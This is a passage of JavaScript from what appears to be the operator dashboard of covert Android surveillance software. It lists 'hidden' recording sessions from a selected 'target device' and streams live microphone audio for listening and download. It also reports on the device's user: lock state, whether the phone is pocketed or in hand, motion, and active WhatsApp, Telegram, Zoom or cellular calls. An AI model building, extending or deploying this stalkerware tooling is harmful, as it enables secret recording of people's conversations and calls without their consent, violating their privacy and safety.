    const shown = state.dashboardSessions.length;
    const total = state.totalSessions || shown;
    if (total === 0) {
        bar.style.display = 'none';
        return;
    }

    const offset = state.sessionOffset || 0;
    const page = Math.floor(offset / STEALTH_PAGE_SIZE) + 1;
    const totalPages = Math.max(1, Math.ceil(total / STEALTH_PAGE_SIZE));
    bar.style.display = 'flex';
    info.textContent = `Page ${page}/${totalPages} · Showing ${shown} of ${total}`;

    if (prevBtn) {
        prevBtn.style.display = offset > 0 ? 'inline-flex' : 'none';
        prevBtn.disabled = Boolean(state.isLoadingMore);
    }
    if (state.hasMoreSessions) {
        const remaining = Math.max(0, total - (offset + shown));
        const nextBatch = Math.min(STEALTH_PAGE_SIZE, remaining);
        nextBtn.style.display = 'inline-flex';
        nextBtn.disabled = Boolean(state.isLoadingMore);
        nextBtn.textContent = state.isLoadingMore ? 'Loading...' : `Next ${nextBatch} ▶`;
    } else {
        nextBtn.style.display = 'none';
    }
}

function updateRemoteSelectUI() {
    if (!ui.remoteClientSelect) return;
    const prevSelected = ui.remoteClientSelect.value;
    const rankStatus = (cid) => {
        const d = state.deviceStatus.find(x => x.client_id === cid);
        if (!d) return 3;
        if (d.status === 'recording') return 0;
        if (d.status === 'idle') return 1;
        return 2;
    };
    const allClients = [...new Set([
        ...state.deviceStatus.map(d => d.client_id),
        ...(state.allKnownClients || []),
        ...state.dashboardSessions.map(s => s.client_name).filter(Boolean)
    ])].sort((a, b) => (rankStatus(a) - rankStatus(b)) || a.localeCompare(b));

    let chosen = prevSelected;
    if (!chosen && allClients.length > 0 && rankStatus(allClients[0]) < 2) {
        chosen = allClients[0];
    }

    const remoteKey = chosen + '|' + allClients.map(c => {
        const d = state.deviceStatus.find(x => x.client_id === c);
        return `${c}:${d ? d.status : 'offline'}`;
    }).join(';');

    if (state.lastRemoteKey === remoteKey) {
        return; // Remote device states unchanged, do not touch DOM
    }
    state.lastRemoteKey = remoteKey;

    function buildGroupedDeviceOptions(clients, selectedVal, emptyLabel) {
        const online = [];
        const offline = [];
        clients.forEach(c => {
            const d = state.deviceStatus.find(x => x.client_id === c);
            const status = d ? d.status : 'offline';
            const icon = status === 'recording' ? '🟢' : (status === 'idle' ? '🟡' : '🔴');
            const opt = `<option value="${escapeHtml(c)}" ${c === selectedVal ? 'selected' : ''}>${icon} ${escapeHtml(c)} (${escapeHtml(status)})</option>`;
            if (status === 'recording' || status === 'idle') online.push(opt);
            else offline.push(opt);
        });
        let html = `<option value="">${emptyLabel}</option>`;
        if (online.length > 0) html += `<optgroup label="🟢 Active / Online">${online.join('')}</optgroup>`;
        if (offline.length > 0) html += `<optgroup label="⚫ Offline / History">${offline.join('')}</optgroup>`;
        return html;
    }

    ui.remoteClientSelect.innerHTML = buildGroupedDeviceOptions(allClients, chosen, 'Select Target Device...');
    ui.remoteClientSelect.value = chosen;

    if (ui.telemetryDeviceSelect) {
        const prevTelemetryClient = ui.telemetryDeviceSelect.value;
        const preferred = (prevTelemetryClient && allClients.includes(prevTelemetryClient))
            ? prevTelemetryClient
            : (prevSelected && allClients.includes(prevSelected))
                ? prevSelected
                : (state.currentSession?.client_name && allClients.includes(state.currentSession.client_name))
                    ? state.currentSession.client_name
                    : (allClients[0] || '');

        ui.telemetryDeviceSelect.innerHTML = buildGroupedDeviceOptions(allClients, preferred, 'Select Device...');
        if (preferred) {
            ui.telemetryDeviceSelect.value = preferred;
            if (!prevTelemetryClient) {
                loadTelemetryFiles(state.currentSession?.session_id || null, preferred);
            }
        }
    }
    updateTargetLockPill(chosen);
    renderFleetMatrix();
}

function updateTargetLockPill(clientId) {
    const pill = document.getElementById('remote-target-pill');
    if (pill) {
        pill.textContent = clientId ? `🎯 Target: ${clientId}` : '🎯 Target: None';
    }
}

function selectTargetDevice(clientId) {
    if (!clientId) return;
    if (ui.remoteClientSelect) {
        ui.remoteClientSelect.value = clientId;
        fetchDeviceLatencyConfig(clientId);
    }
    if (ui.telemetryDeviceSelect) {
        const opt = Array.from(ui.telemetryDeviceSelect.options).find(o => o.value === clientId);
        if (opt) ui.telemetryDeviceSelect.value = clientId;
    }
    updateTargetLockPill(clientId);
    loadTelemetryFiles(state.currentSession?.session_id || null, clientId);

    const tel = state.telemetryByClient[clientId] || state.deviceStatus.find(d => d.client_id === clientId)?.last_telemetry;
    resetTelemetryHud(clientId);
    if (tel) {
        handleLiveTelemetryMessage(tel, { fromSnapshot: true });
    }

    const liveSess = (state.sessions || []).find(s => s.client_name === clientId);
    if (liveSess && (!state.currentSession || state.currentSession.session_id !== liveSess.session_id)) {
        if (ui.select) ui.select.value = liveSess.session_id;
        loadSession(liveSess.session_id);
    }
    renderFleetMatrix();
}

function renderFleetMatrix() {
    const wrap = document.getElementById('fleet-status-matrix');
    const grid = document.getElementById('fleet-grid');
    const countEl = document.getElementById('fleet-count-label');
    if (!grid || (wrap && wrap.style.display === 'none')) return;

    const allIds = [...new Set([
        ...state.deviceStatus.map(d => d.client_id),
        ...(state.allKnownClients || []),
        ...state.dashboardSessions.map(s => s.client_name).filter(Boolean)
    ])];

    if (countEl) countEl.textContent = `${allIds.length} UNIT${allIds.length !== 1 ? 'S' : ''}`;

    if (allIds.length === 0) {
        grid.innerHTML = '<div class="fleet-card" style="opacity:0.65;">No Android devices registered yet.</div>';
        return;
    }

    const activeTarget = ui.remoteClientSelect?.value || state.currentSession?.client_name || '';
    grid.innerHTML = allIds.slice(0, 9).map((cid) => {
        const dev = state.deviceStatus.find(d => d.client_id === cid);
        const tel = state.telemetryByClient[cid] || dev?.last_telemetry || {};
        const status = dev?.status || 'offline';
        const isActive = cid === activeTarget;
        const isAutoStop = Boolean(tel.autoStopped) && !tel.mainRecording && !tel.hiddenRecording;

        let statusColor = '#64748b';
        let statusLabel = '● OFFLINE';
        if (status === 'recording') { statusColor = '#34d399'; statusLabel = '● REC'; }
        else if (status === 'idle') { statusColor = '#fbbf24'; statusLabel = '● STANDBY'; }

        const btnStr = tel.lastMainBtn ? `Btn:${tel.lastMainBtn}` : 'Btn:--';
        const batStr = tel.battery !== undefined ? `${tel.battery}%` : '--%';
        const netStr = tel.netOn === false ? 'Net:OFF' : (tel.netType || 'Net:--');
        const stopStr = isAutoStop ? 'AUTO-STOP' : (tel.lastStopSource === 'USER_CLICK' ? 'UserStop' : 'OK');

        return `
            <button type="button" class="fleet-card ${isActive ? 'fleet-card--active' : ''} ${isAutoStop ? 'fleet-card--alert' : ''}" onclick="selectTargetDevice('${escapeHtml(cid)}')">
                <div class="fleet-card__head">
                    <span class="fleet-card__id">${escapeHtml(cid)}</span>
                    <span class="fleet-card__status" style="color:${statusColor};">${statusLabel}</span>
                </div>
                <div class="fleet-card__meta">${escapeHtml(btnStr)} | ${escapeHtml(stopStr)} | 🔋${escapeHtml(batStr)} | ${escapeHtml(netStr)}</div>
            </button>
        `;
    }).join('');
}

function pushIncidentEvent(label, clientId, isAlert = false) {
    const time = liveLogFormatTime(new Date().toISOString());
    const item = { time, label, clientId: clientId || 'Device', isAlert };
    state.incidentEvents.unshift(item);
    if (state.incidentEvents.length > 14) state.incidentEvents.pop();

    const bar = document.getElementById('incident-ticker-bar');
    if (bar) bar.style.display = 'flex';
    const wrap = document.getElementById('incident-items');
    if (!wrap) return;
    wrap.innerHTML = state.incidentEvents.map((ev) => {
        const cls = ev.isAlert ? 'incident-pill incident-pill--alert' : 'incident-pill incident-pill--ok';
        return `<button type="button" class="${cls}" onclick="focusLogSearch('${escapeHtml(ev.clientId)}')" title="Filter telemetry logs for ${escapeHtml(ev.clientId)}">${escapeHtml(ev.time)} [${escapeHtml(ev.clientId)}] ${escapeHtml(ev.label)}</button>`;
    }).join('');
}

function focusLogSearch(keyword) {
    const inp = document.getElementById('livelog-search');
    if (inp) {
        inp.value = keyword || '';
        liveLogState.searchQuery = (keyword || '').trim().toLowerCase();
        if (typeof liveLogRebuildBox === 'function') liveLogRebuildBox();
        document.getElementById('sec-livelogs')?.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
    }
}

function setCommandPipeline(stage, cmd, detail) {
    const s1 = document.getElementById('ack-step-sent');
    const s2 = document.getElementById('ack-step-deliv');
    const s3 = document.getElementById('ack-step-ack');
    if (!s1 || !s2 || !s3) return;
    const nowStr = liveLogFormatTime(new Date().toISOString());

    s1.className = 'ack-step ack-step--done';
    s1.innerHTML = `<strong>1. SENT (${escapeHtml(cmd)})</strong><span>${escapeHtml(nowStr)}</span>`;

    if (stage === 'sending') {
        s2.className = 'ack-step ack-step--warn';
        s2.innerHTML = '<strong>2. WS LINK</strong><span>Sending...</span>';
        s3.className = 'ack-step';
        s3.innerHTML = '<strong>3. APK ACK</strong><span>Waiting</span>';
    } else if (stage === 'delivered') {
        s2.className = 'ack-step ack-step--done';
        s2.innerHTML = `<strong>2. WS LINK</strong><span>${escapeHtml(detail || 'Pushed live')}</span>`;
        s3.className = 'ack-step ack-step--warn';
        s3.innerHTML = '<strong>3. APK ACK</strong><span>Awaiting...</span>';
    } else if (stage === 'queued') {
        s2.className = 'ack-step ack-step--warn';
        s2.innerHTML = `<strong>2. WS LINK</strong><span>${escapeHtml(detail || 'Queued offline')}</span>`;
        s3.className = 'ack-step';
        s3.innerHTML = '<strong>3. APK ACK</strong><span>Pending online</span>';
    } else if (stage === 'acked') {
        s2.className = 'ack-step ack-step--done';
        s3.className = 'ack-step ack-step--done';
        s3.innerHTML = `<strong>3. APK ACK</strong><span>${escapeHtml(detail || 'Confirmed')}</span>`;
    } else if (stage === 'error') {
        s2.className = 'ack-step';
        s2.innerHTML = `<strong>2. WS LINK</strong><span>${escapeHtml(detail || 'Failed')}</span>`;
    }
}

function updateClientFilterUI(clientItems) {
    if (!ui.clientFilter) return;
    const selectedClient = ui.clientFilter.value;
    const rawClients = (clientItems || []).map(item => typeof item === 'string' ? item : item?.client_name);
    const clients = [...new Set(rawClients.filter(Boolean))].sort();
    const clientsKey = clients.join('|');

    if (state.lastClientsKey === clientsKey) {
        return; // Device list unchanged, preserve dropdown
    }
    state.lastClientsKey = clientsKey;

    let filterHtml = '<option value="">All Devices / Clients</option>';
    clients.forEach(c => {
        const safe = escapeHtml(c);
        filterHtml += `<option value="${safe}" ${c === selectedClient ? 'selected' : ''}>📱 ${safe}</option>`;
    });
    ui.clientFilter.innerHTML = filterHtml;
    ui.clientFilter.value = selectedClient;
}

function clearStealthSessionFilters() {
    const needFetch = state.sessionStatusFilter !== 'all' || Boolean(ui.clientFilter && ui.clientFilter.value) || (state.sessionOffset || 0) > 0;
    state.sessionSearchQuery = '';
    state.sessionStatusFilter = 'all';
    state.sessionOffset = 0;
    const searchEl = document.getElementById('stealth-session-search');
    if (searchEl) searchEl.value = '';
    document.querySelectorAll('#stealth-status-pills .status-pill-btn').forEach((b) => {
        b.classList.toggle('active', b.dataset.status === 'all');
    });
    if (ui.clientFilter && ui.clientFilter.value) {
        ui.clientFilter.value = '';
    }
    if (needFetch) {
        state.sessionLimit = STEALTH_PAGE_SIZE;
        state.lastSessionsFingerprint = '';
        fetchAllSessions();
        return;
    }
    renderSessionsList();
}

function renderSessionsList() {
    const allSessions = state.dashboardSessions;
    const filterVal = ui.clientFilter ? ui.clientFilter.value : '';
    let sessions = filterVal ? allSessions.filter(s => s.client_name === filterVal) : allSessions;
    if (state.sessionStatusFilter === 'live') {
        sessions = sessions.filter(s => s.status === 'live');
    } else if (state.sessionStatusFilter === 'calls') {
        sessions = sessions.filter(s => Number(s.in_call) > 0 || Number(s.mic_in_use) > 0);
    }
    if (state.sessionSearchQuery) {
        const q = state.sessionSearchQuery;
        sessions = sessions.filter(s =>
            `${s.client_name || ''} ${s.device_info || ''} ${s.session_id || ''} ${s.title || ''}`.toLowerCase().includes(q)
        );
    }
    const total = state.totalSessions || sessions.length;

    if (ui.sessionCount) {
        ui.sessionCount.textContent = total > sessions.length
            ? `Showing ${sessions.length} of ${total} hidden sessions`
            : `${sessions.length} hidden session${sessions.length !== 1 ? 's' : ''}`;
    }

    const scrollEl = document.getElementById('stealth-session-scroll');
    const prevScrollTop = scrollEl ? scrollEl.scrollTop : 0;

    if (sessions.length === 0) {
        const hasFilters = Boolean(filterVal || state.sessionSearchQuery || state.sessionStatusFilter !== 'all');
        const emptyLabel = state.sessionStatusFilter === 'live' && !filterVal && !state.sessionSearchQuery
            ? 'No live hidden broadcasts right now.'
            : `No hidden sessions match current filters in loaded ${allSessions.length}.`;
        const btnLabel = state.sessionStatusFilter === 'live' && !filterVal && !state.sessionSearchQuery
            ? 'Show All Past Sessions'
            : 'Clear Filters';
        ui.sessionList.innerHTML = hasFilters
            ? `<li class="empty-state">${emptyLabel}<div class="empty-state__actions"><button type="button" class="mini-ctrl-btn" onclick="clearStealthSessionFilters()">${btnLabel}</button></div></li>`
            : '<li class="empty-state">No hidden broadcast sessions recorded.</li>';
    } else {
        ui.sessionList.innerHTML = generateSessionsHtml(sessions);
    }

    if (scrollEl && prevScrollTop > 0) {
        scrollEl.scrollTop = prevScrollTop;
    }
    updateStealthPaginationUI();
}

function generateSessionsHtml(sessionsArray) {
    return sessionsArray.map(s => {
        const isLive = s.status === 'live';
        const statusClass = isLive ? 'live' : 'ended';
        const badgeText = isLive ? '● LIVE' : 'ENDED';
        const duration = formatTime(s.total_duration || 0);
        const dateStr = formatIST(s.created_at);
        const sizeStr = formatSize(s.total_bytes || 0);
        const client = s.client_name || 'Unknown Device';
        const shortId = s.session_id.slice(0, 8);
        const hlsUrl = `${window.location.origin}/storage/sessions/${s.session_id}/hls/vod.m3u8`;
        const downloadUrl = `/api/v1/broadcasts/${s.session_id}/export-channel`;
        const chunkZipUrl = `/api/v1/broadcasts/${s.session_id}/export-channel?format=zip`;

        return `
            <li class="session-card session-card--${statusClass}">
                <div class="session-card__header">
                    <div class="session-card__device">
                        <label class="session-card__select" style="display: flex; align-items: center; margin-right: 8px; cursor: pointer;" title="Select for Batch Actions">
                            <input type="checkbox" class="session-select-check" data-id="${s.session_id}" ${selectedSessionIds.has(s.session_id) ? 'checked' : ''} onchange="toggleSessionSelect('${s.session_id}', this.checked)" style="width: 17px; height: 17px; accent-color: #7c5cfc; cursor: pointer;">
                        </label>
                        <div class="device-icon ${isLive ? 'device-icon--live' : ''}">📱</div>
                        <div class="device-details">
                            <div class="session-card__title">
                                <span class="client-name">${client}</span>
                                <span class="badge badge--${statusClass}">${badgeText}</span>
                                ${isLive ? `<span class="live-ping-dot" title="Streaming Live"></span>` : ''}
                            </div>
                            <div class="device-sub">${s.device_info || 'Android Device'}</div>
                        </div>
                    </div>

                    <div class="session-card__quick-play">
                        <button class="btn-quick-play ${isLive ? 'btn-quick-play--live' : ''}" onclick="loadSession('${s.session_id}')" title="Listen in Live Player">
                            ▶ ${isLive ? 'Listen Live' : 'Play Recording'}
                        </button>
                    </div>
                </div>

                <div class="session-card__meta-bar">
                    <div class="meta-chip" title="Total Duration">
                        <span class="meta-chip__icon">⏱️</span>
                        <span class="meta-chip__val">${duration}</span>
                    </div>
                    <div class="meta-chip" title="Total Chunks">
                        <span class="meta-chip__icon">📦</span>
                        <span class="meta-chip__val">${(s.total_chunks || 0).toLocaleString()} chunks</span>
                    </div>
                    <div class="meta-chip" title="Audio Data Size">
                        <span class="meta-chip__icon">💾</span>
                        <span class="meta-chip__val">${sizeStr}</span>
                    </div>
                    <div class="meta-chip" title="Session Started (IST)">
                        <span class="meta-chip__icon">📅</span>
                        <span class="meta-chip__val">${dateStr}</span>
                    </div>
                    <div class="meta-chip meta-chip--id" onclick="copySessionId('${s.session_id}')" title="Copy Session ID">
                        <span class="meta-chip__icon">🆔</span>
                        <code class="meta-chip__code">${shortId}...</code>
                    </div>
                </div>

                <div class="session-card__toolbar">
                    <div class="action-group-primary">
                        <button class="action-btn action-btn--pro" onclick="openDownloaderModal('${hlsUrl}')" title="High-Speed Segment Downloader">
                            <span class="action-btn__icon">🚀</span>
                            <span>Pro Download</span>
                        </button>
                        <a href="${downloadUrl}" target="_blank" class="action-btn action-btn--audio" title="Download Audio File">
                            <span class="action-btn__icon">📥</span>
                            <span>Download Audio</span>
                        </a>
                        <a href="${chunkZipUrl}" target="_blank" class="action-btn action-btn--zip" title="Download Chunks ZIP">
                            <span class="action-btn__icon">🗜️</span>
                            <span>Chunks ZIP</span>
                        </a>
                        <a href="/chunk-merger.html?session_id=${encodeURIComponent(s.session_id)}" target="_blank" class="action-btn action-btn--studio" title="Merge, Cut, Trim & Download Audio in Studio">
                            <span class="action-btn__icon">✂️</span>
                            <span>Trim &amp; Merge</span>
                        </a>
                    </div>

                    <div class="action-group-secondary">
                        <button class="action-btn action-btn--ghost" onclick="copyHlsLink('${hlsUrl}')" title="Copy Stream URL">
                            <span class="action-btn__icon">🔗</span>
                            <span>Copy Link</span>
                        </button>
                        ${isLive ? `
                        <button class="action-btn action-btn--rotate" onclick="rotateLiveSession('${s.session_id}')" title="End current session & start a new live session">
                            <span class="action-btn__icon">🔁</span>
                            <span>New Session</span>
                        </button>
                        <button class="action-btn action-btn--warning" onclick="endLiveSession('${s.session_id}')" title="End this session">
                            <span class="action-btn__icon">⏹️</span>
                            <span>End Session</span>
                        </button>` : `
                        <button class="action-btn action-btn--reactivate" onclick="activateSession('${s.session_id}')" title="Make Live">
                            <span class="action-btn__icon">🔄</span>
                            <span>Make Live</span>
                        </button>`}
                        <button class="action-btn action-btn--danger" onclick="openDeleteModal('${s.session_id}')" title="Delete Session">
                            <span class="action-btn__icon">🗑️</span>
                        </button>
                    </div>
                </div>
            </li>
        `;
    }).join('');
}

// ════════════════════════════════════════════════════════════════════════════
// PLAYER & HLS STREAMING
// ════════════════════════════════════════════════════════════════════════════

function loadSession(sessionId) {
    if (!sessionId) return;
    const session = state.sessions.find(s => s.session_id === sessionId)
        || state.dashboardSessions.find(s => s.session_id === sessionId);
    if (!session) return;

    state.currentSession = session;
    if (window.innerWidth <= 1024 && ui.secPlayer?.scrollIntoView) {
        ui.secPlayer.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
    }
    ui.trackName.textContent = session.client_name || 'Android Device';
    ui.trackMeta.textContent = session.device_info ? `Device: ${session.device_info}` : `ID: ${session.session_id}`;
    ui.overlay.style.display = 'none';
    if (ui.telemetryDeviceSelect && session.client_name) {
        const opt = Array.from(ui.telemetryDeviceSelect.options).find(o => o.value === session.client_name);
        if (opt) ui.telemetryDeviceSelect.value = session.client_name;
    }
    loadTelemetryFiles(session.session_id, session.client_name || ui.telemetryDeviceSelect?.value || '');

    const isLive = session.status === 'live';
    const streamUrl = isLive
        ? `${window.location.origin}/storage/sessions/${session.session_id}/hls/live.m3u8`
        : `${window.location.origin}/storage/sessions/${session.session_id}/hls/vod.m3u8`;

    if (Hls.isSupported()) {
        if (hls) hls.destroy();
        hls = new Hls({
            liveSyncDurationCount: 1,           // Play immediately as soon as 1 segment arrives (ultra-low lag)
            liveMaxLatencyDurationCount: 2,     // Stay tightly clamped to live edge
            maxLiveSyncPlaybackRate: 1.15,      // YouTube-style: automatically speeds up by 1.15x if behind live edge
            enableWorker: true,
            lowLatencyMode: true,
            backBufferLength: 600,              // Keep 10 minutes of audio in buffer for smooth time-shift rewinding
        });

        let manifestRetries = 0;
        let mediaRecoveries = 0;
        hls.loadSource(streamUrl);
        hls.attachMedia(ui.audio);

        hls.on(Hls.Events.MANIFEST_PARSED, () => {
            manifestRetries = 0;
            ui.btnPlay.disabled = false;
            ui.btnRewind.disabled = false;
            applyPlaybackSpeed(ui.speedSelect?.value || 1.0);
            initAudioContext();
            if (audioCtx && audioCtx.state === 'suspended') {
                audioCtx.resume().catch(() => {});
            }
            ui.audio.play().catch(() => setPlayingState(false));
            startVisualizer();
        });

        hls.on(Hls.Events.ERROR, (_event, data) => {
            if (!data?.fatal || !hls) return;
            if (data.type === Hls.ErrorTypes.NETWORK_ERROR && manifestRetries < 3) {
                manifestRetries++;
                if (ui.playerStateBadge) ui.playerStateBadge.textContent = `State: Retrying (${manifestRetries}/3)...`;
                setTimeout(() => hls?.loadSource(streamUrl), 1200);
            } else if (data.type === Hls.ErrorTypes.MEDIA_ERROR && mediaRecoveries < 2) {
                mediaRecoveries++;
                hls.recoverMediaError();
            } else {
                if (ui.playerStateBadge) ui.playerStateBadge.textContent = 'State: Stream Error';
                hls.destroy();
                hls = null;
            }
        });

        hls.on(Hls.Events.LEVEL_LOADED, (_event, data) => {
            const details = data.details;
            if (details.live) {
                ui.liveIndicator.textContent = 'LIVE';
                ui.liveIndicator.className = 'live-pill live-pill--active';
                if (details.fragments && details.fragments.length > 0) {
                    const latestFrag = details.fragments[details.fragments.length - 1];
                    const fragUrl = latestFrag.relurl || latestFrag.url || '';
                    const baseName = fragUrl.split('/').pop().split('?')[0];
                    parseTelemetryFromSegmentName(baseName);
                }
            } else {
                ui.liveIndicator.textContent = 'RECORDED';
                ui.liveIndicator.className = 'live-pill live-pill--vod';
            }
        });

        hls.on(Hls.Events.FRAG_CHANGED, (_event, data) => {
            if (data && data.frag) {
                const chunkUrl = data.frag.relurl || data.frag.url || '';
                const baseName = chunkUrl.split('/').pop().split('?')[0];
                const chunkEl = document.getElementById('stealth-current-chunk-name');
                if (chunkEl) chunkEl.textContent = baseName;
                parseTelemetryFromSegmentName(baseName);
            }
        });
    } else if (ui.audio.canPlayType('application/vnd.apple.mpegurl')) {
        ui.audio.src = streamUrl;
        ui.audio.play().catch(() => setPlayingState(false));
    }
}

function parseTelemetryFromSegmentName(segUrl) {
    const mnMatch = segUrl.match(/_MN([01])/);
    const bMatch = segUrl.match(/_B(-?\d+)/);
    const sMatch = segUrl.match(/_S(-?\d+)/);
    const oMatch = segUrl.match(/_O([A-Z]{3})/);
    const dMatch = segUrl.match(/_D([01])/);
    const uMatch = segUrl.match(/_U([01])/);
    const cMatch = segUrl.match(/_(C[A-Z0-9]+)/) || segUrl.match(/_(USB|AC|BAT|WIR)(?=_|\.|$)/);
    const rMatch = segUrl.match(/_(R[A-Z0-9]+)/);
    const vMatch = segUrl.match(/_V([01])/);
    const dbMatch = segUrl.match(/_dB(\d+)/);

    const tMatch = segUrl.match(/_T(\d+)/);
    const mMatch = segUrl.match(/_M([01])/);
    const pMatch = segUrl.match(/_P([A-Z]+)/);
    const aMatch = segUrl.match(/_(A[A-Z0-9]+)/);

    // Main App Recording state
    if (mnMatch && ui.telemetryMainAppBadge) {
        const isMainOn = mnMatch[1] === '1';
        ui.telemetryMainAppBadge.textContent = isMainOn ? '🔴 Main App: RECORDING' : '⚪ Main App: Standby';
        ui.telemetryMainAppBadge.className = isMainOn ? 'status-badge status-badge--red' : 'status-badge';
    }

    // Battery
    if (bMatch && ui.telemetryBatteryBadge) {
        const pct = parseInt(bMatch[1], 10);
        ui.telemetryBatteryBadge.textContent = pct >= 0 ? `🔋 Battery: ${pct}%` : '🔋 Battery: --%';
    }

    // Audio Route
    if (oMatch && ui.telemetryRouteBadge) {
        const code = oMatch[1];
        const names = { 'SPK': '🔊 Speaker', 'JCK': '🎧 Wired Jack', 'BLU': '📡 Bluetooth' };
        ui.telemetryRouteBadge.textContent = names[code] || `🔊 Output: ${code}`;
    }

    // 1. Screen & Lock State
    if (dMatch && ui.telemetryScreenBadge) {
        const isScreenOn = dMatch[1] === '1';
        const isUnlocked = uMatch ? uMatch[1] === '1' : false;
        if (isScreenOn) {
            if (isUnlocked) {
                ui.telemetryScreenBadge.textContent = '📱 Screen: ON (Unlocked)';
                ui.telemetryScreenBadge.className = 'status-badge status-badge--cyan';
            } else {
                ui.telemetryScreenBadge.textContent = '📱 Screen: ON (Locked)';
                ui.telemetryScreenBadge.className = 'status-badge status-badge--yellow';
            }
        } else {
            ui.telemetryScreenBadge.textContent = '🌑 Screen: OFF';
            ui.telemetryScreenBadge.className = 'status-badge';
        }
    }

    // 2. Power Source / PC Connection
    if (cMatch && ui.telemetryPowerBadge) {
        const pCode = cMatch[1];
        if (pCode === 'CUSB') {
            ui.telemetryPowerBadge.textContent = '💻 Power: USB (PC Connected)';
            ui.telemetryPowerBadge.className = 'status-badge status-badge--purple';
        } else if (pCode === 'CAC') {
            ui.telemetryPowerBadge.textContent = '⚡ Power: Wall AC Charging';
            ui.telemetryPowerBadge.className = 'status-badge status-badge--green';
        } else if (pCode === 'CWIR') {
            ui.telemetryPowerBadge.textContent = '🛜 Power: Wireless Charging';
            ui.telemetryPowerBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryPowerBadge.textContent = '🔋 Power: On Battery';
            ui.telemetryPowerBadge.className = 'status-badge';
        }
    }

    // 3. Ringer Mode
    if (rMatch && ui.telemetryRingerBadge) {
        const rCode = rMatch[1];
        if (rCode === 'RS') {
            ui.telemetryRingerBadge.textContent = '🔇 Ringer: Silent';
            ui.telemetryRingerBadge.className = 'status-badge status-badge--orange';
        } else if (rCode === 'RV') {
            ui.telemetryRingerBadge.textContent = '📳 Ringer: Vibrate';
            ui.telemetryRingerBadge.className = 'status-badge status-badge--yellow';
        } else {
            ui.telemetryRingerBadge.textContent = '🔔 Ringer: Normal';
            ui.telemetryRingerBadge.className = 'status-badge';
        }
    }

    // 4. Voice / Speech & Decibels
    if (vMatch || dbMatch) {
        const isVoice = vMatch ? vMatch[1] === '1' : false;
        const db = dbMatch ? parseInt(dbMatch[1], 10) : 0;
        updateAudioMeter(isVoice, db);
    }

    // 5. Active Call & Mic App
    if (aMatch && ui.telemetryCallAppBadge) {
        const aCode = aMatch[1];
        if (aCode === 'AWA') {
            ui.telemetryCallAppBadge.textContent = '🟢 Call: WhatsApp';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--green';
        } else if (aCode === 'AIG') {
            ui.telemetryCallAppBadge.textContent = '🟣 Call: Instagram';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--purple';
        } else if (aCode === 'ATG') {
            ui.telemetryCallAppBadge.textContent = '🔵 Call: Telegram';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--cyan';
        } else if (aCode === 'AZOOM') {
            ui.telemetryCallAppBadge.textContent = '💻 Call: Zoom';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--blue';
        } else if (aCode === 'AMEET') {
            ui.telemetryCallAppBadge.textContent = '📹 Call: Google Meet';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--green';
        } else if (aCode === 'ACELL') {
            ui.telemetryCallAppBadge.textContent = '📞 Call: Cellular Phone';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--yellow';
        } else if (aCode === 'AMIC') {
            ui.telemetryCallAppBadge.textContent = '🎙️ Mic: In Use (External App)';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--orange';
        } else if (aCode === 'AVOIP') {
            ui.telemetryCallAppBadge.textContent = '🌐 Call: VoIP (Encrypted)';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--cyan';
        } else if (aCode !== 'AIDLE') {
            ui.telemetryCallAppBadge.textContent = `📞 Call: ${aCode.replace(/^A/, '')}`;
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--yellow';
        } else {
            ui.telemetryCallAppBadge.textContent = '📞 Call: None';
            ui.telemetryCallAppBadge.className = 'status-badge';
        }
    }

    // 6. Posture (Pocket / Desk / Hand)
    if (pMatch && ui.telemetryPostureBadge) {
        const pCode = pMatch[1];
        if (pCode === 'POCK') {
            ui.telemetryPostureBadge.textContent = '👖 Posture: In Pocket / Face-Down';
            ui.telemetryPostureBadge.className = 'status-badge status-badge--purple';
        } else if (pCode === 'DESK') {
            ui.telemetryPostureBadge.textContent = '🪵 Posture: On Desk (Face-Up)';
            ui.telemetryPostureBadge.className = 'status-badge status-badge--cyan';
        } else if (pCode === 'OPEN') {
            ui.telemetryPostureBadge.textContent = '✋ Posture: In Hand (Active)';
            ui.telemetryPostureBadge.className = 'status-badge status-badge--green';
        } else {
            ui.telemetryPostureBadge.textContent = `📱 Posture: ${pCode}`;
            ui.telemetryPostureBadge.className = 'status-badge';
        }
    }

    // 7. Battery Temperature
    if (tMatch && ui.telemetryTempBadge) {
        const temp = parseInt(tMatch[1], 10);
        ui.telemetryTempBadge.textContent = temp > 0 ? `🌡️ Temp: ${temp}°C` : '🌡️ Temp: --°C';
        ui.telemetryTempBadge.className = temp >= 40 ? 'status-badge status-badge--red' : 'status-badge';
    }

    // 8. Physical Motion
    if (mMatch && ui.telemetryMotionBadge) {
        const isMoving = mMatch[1] === '1';
        if (isMoving) {
            ui.telemetryMotionBadge.textContent = '🏃 Motion: Moving / Picked Up';
            ui.telemetryMotionBadge.className = 'status-badge status-badge--green';
        } else {
            ui.telemetryMotionBadge.textContent = '🪑 Motion: Still';
            ui.telemetryMotionBadge.className = 'status-badge';
        }
    }
}

function formatTelemetryTimeShort(ms) {
    if (!ms || Number(ms) <= 0) return '';
    try {
        return new Date(Number(ms)).toLocaleTimeString('en-IN', { timeZone: 'Asia/Kolkata', hour12: false }) + ' IST';
    } catch {
        return '';
    }
}

function applyMainControlTelemetry(msg) {
    if (!msg) return;
    if (msg.clientId) {
        state.telemetryByClient[msg.clientId] = {
            ...(state.telemetryByClient[msg.clientId] || {}),
            ...msg,
        };
    }
    if (msg.mainRecording !== undefined && ui.telemetryMainAppBadge) {
        const isMainOn = Boolean(msg.mainRecording);
        ui.telemetryMainAppBadge.textContent = isMainOn ? '🔴 Main App: RECORDING' : '⚪ Main App: Standby';
        ui.telemetryMainAppBadge.className = isMainOn ? 'status-badge status-badge--red' : 'status-badge';
    }
    if (ui.telemetryLastBtnBadge && msg.lastMainBtn !== undefined) {
        const btn = String(msg.lastMainBtn || 'NONE').toUpperCase();
        const atStr = formatTelemetryTimeShort(msg.lastMainBtnAt);
        const atSuffix = atStr ? ` (${atStr})` : '';
        if (btn === 'START') {
            ui.telemetryLastBtnBadge.textContent = `▶ App Button: START${atSuffix}`;
